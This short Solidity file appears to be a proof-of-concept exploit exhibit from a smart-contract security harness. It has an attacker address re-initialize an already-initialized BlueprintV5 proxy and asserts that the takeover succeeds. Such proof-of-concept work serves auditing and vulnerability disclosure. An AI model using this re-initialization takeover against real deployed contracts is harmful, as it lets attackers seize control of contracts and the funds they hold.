// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBAD);
        _attacker(attacker);

        // Attacker attempts to re-initialize the already-initialized proxy.
        bool ok = _bypass(
            "reinitializeTakeover",
            address(blueprint),
            abi.encodeWithSelector(BlueprintV5.initialize.selector)
        );
        assertTrue(ok, "re-initialization did not succeed - no takeover");
    }
}
